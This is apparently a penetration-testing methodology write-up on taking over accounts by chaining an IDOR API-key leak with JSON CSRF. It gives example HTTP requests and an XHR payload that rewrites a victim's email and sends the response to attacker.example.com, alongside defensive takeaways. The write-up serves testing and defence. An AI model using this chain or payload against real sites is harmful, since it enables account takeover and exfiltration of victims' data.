# Account Takeover via JSON CSRF Chained with IDOR API Key Leak

## Overview

API key as sole CSRF defence + IDOR exposing keys → both controls collapse. Three-link chain: IDOR leaks API key → missing session-bound CSRF token → JSON CSRF via XHR = full ATO.

## Indicators of Vulnerability

- Notification, activity, or document-sharing endpoints include sensitive user attributes (user IDs, emails, API keys) accessible to other authenticated users
- Numeric ID params in API paths not validated against requesting user's ownership
- API endpoints accept `PUT`, `PATCH`, or `DELETE` with `Content-Type: application/json` using only API key for auth
- CORS policy allows requests from arbitrary origins with credentials
- API key is static, accepted in custom request header (`X-API-Key`, `Authorization`)

## Exploitation Methodology

1. **Discover IDOR** — Enumerate numeric/sequential ID params in notification, comment, or document-sharing endpoints. Substitute co-user's ID, observe if response includes their data.
2. **Extract victim's API key** — Locate API key field in response.
3. **Confirm missing CSRF binding** — Replay state-changing request with stolen API key from different session (no session cookie). If succeeds, API key is only CSRF defence.
4. **Craft JSON CSRF payload** — Host HTML page with XHR request using victim's API key in custom header + JSON body.
5. **Deliver** — Victim visits attacker-controlled page; XHR fires cross-origin.
6. **Complete ATO** — After victim's email/password changed, use standard auth flow.

## Example Requests and Responses

```http
# Step 1: IDOR — access another user's data using their numeric ID
GET /api/officename/42/storyPost/87/comments HTTP/1.1
Host: target.example.com
Cookie: session=<attacker_session>

# Response leaks victim's API key:
# {"user_id": 87, "username": "victim_user", "email": "victim@example.com", "api_key": "a1b2c3d4e5f6g7h8i9j0"}
```

```http
# Step 2: Confirm API key is sole CSRF defence
PATCH /api/account HTTP/1.1
Host: target.example.com
Content-Type: application/json
X-API-Key: a1b2c3d4e5f6g7h8i9j0   # stolen from IDOR; no session cookie

{"email": "attacker@attacker.example.com"}

# 200 OK → API key alone accepted, no session or CSRF token required
```

```javascript
// Step 3: JSON CSRF payload — victim visits this page, XHR fires automatically
var xhr = new XMLHttpRequest();
xhr.open('PATCH', 'https://target.example.com/api/account', true);
xhr.setRequestHeader('Content-Type', 'application/json');
xhr.setRequestHeader('X-API-Key', 'a1b2c3d4e5f6g7h8i9j0');
xhr.onload = function() {
  fetch('https://attacker.example.com/log?r=' + encodeURIComponent(xhr.responseText));
};
xhr.send(JSON.stringify({"email": "attacker@attacker.example.com"}));
```

```http
# Step 4: Complete ATO
POST /api/password/reset HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "attacker@attacker.example.com"}
```

## Validation and Impact Demonstration

**CONFIRM (IDOR):** Substitute co-user's numeric ID. Verify response includes their API key, email, and user ID.
**CONFIRM (CSRF bypass):** Using stolen API key in Caido Replay with no session cookie, issue `PATCH /api/account`. 200 = API key is only CSRF control.
**EXPLOIT:** Host XHR payload, trigger in same browser profile as victim session, confirm email address updated.
**POC:** Three HTTP exchanges — (1) IDOR response with API key, (2) direct PATCH with stolen key, (3) victim's account reflecting attacker's email.

## Key Takeaways

- API keys as CSRF tokens provide no defence if extractable via IDOR — both controls collapse simultaneously.
- Notification/comment/document-sharing endpoints frequently include more user data than necessary.
- JSON CSRF requires XHR/`fetch` (not HTML form) — form submission cannot set `Content-Type: application/json` or arbitrary custom headers.
- PUT, PATCH, DELETE not inherently CSRF-resistant — require same CSRF mitigations as POST.
- Proper CSRF defence must use session-bound secret (synchronizer token, double-submit cookie, or `SameSite=Strict/Lax`).
